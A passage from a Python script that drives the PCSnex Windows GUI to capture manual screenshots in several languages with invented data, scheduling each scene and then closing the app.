        page._parent_canvas.yview_moveto(1.0)

    @step(1500)
    def s_config2_shot():
        page = app.pages["config"]
        shoot("19-config-2", app, [(1, tree_cell(app, app.fw_table.tree, 0, "#1"), None, (40, 45)),
                                   (2, find(page, ctk.CTkButton, tr("Sblocca tutto")), "t", (0, -40)),
                                   (3, app.lang_menu, "t", (0, -40)),
                                   (4, find(page, ctk.CTkButton, tr("Controlla aggiornamenti")), "t", (0, -40))])

    @step(500)
    def s_about():
        from pcsnex.gui import about
        about.show(app, app.fonts)

    @step(2000)
    def s_about_shot():
        from customtkinter import CTkToplevel
        w = [x for x in app.winfo_children() if isinstance(x, CTkToplevel)][-1]
        shoot("20-about", w, [])
        w.destroy()

    @step(500)
    def s_end():
        print(f"[{lang}] {len(shots)} immagini in {out}", flush=True)
        try:
            app._toggle_monitor()
        except Exception:  # noqa: BLE001
            pass
        app._on_close()

    def run(i=0):
        if i >= len(steps):
            return
        if ONLY and ONLY <= set(shots) and i < len(steps) - 1:
            i = len(steps) - 1                      # fatte quelle richieste: solo la chiusura
        delay, fn = steps[i]

        def go():
            try:
                fn()
            except Exception:  # noqa: BLE001 - una scena rotta non deve fermare le altre
                import traceback
                traceback.print_exc()
            run(i + 1)
        app.after(delay, go)

    run()
    app.mainloop()
    if not keep:
        shutil.rmtree(work, ignore_errors=True)


def main() -> int:
    ap = argparse.ArgumentParser(description="Screenshot del manuale di PCSnex (invisibili, dati inventati)")
    ap.add_argument("--lang", default=",".join(LANGS))
    ap.add_argument("--one", help=argparse.SUPPRESS)
    ap.add_argument("--keep", action="store_true", help="non cancellare la cartella di lavoro temporanea")
    ap.add_argument("--only", default="", help="solo questi screenshot, per esempio 02-terms (gli altri restano)")
    a = ap.parse_args()
    if a.only:
        os.environ["PCSNEX_MANUAL_ONLY"] = a.only
    if os.name != "nt":
        sys.exit("make_manual.py: serve Windows (PrintWindow)")
    if a.one:
        one_language(a.one, a.keep)
        return 0
    for lang in [x.strip() for x in a.lang.split(",") if x.strip()]:
        r = subprocess.run([sys.executable, __file__, "--one", lang] + (["--keep"] if a.keep else []), cwd=ROOT)
        if r.returncode:
            print(f"[{lang}] errore {r.returncode}", file=sys.stderr)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
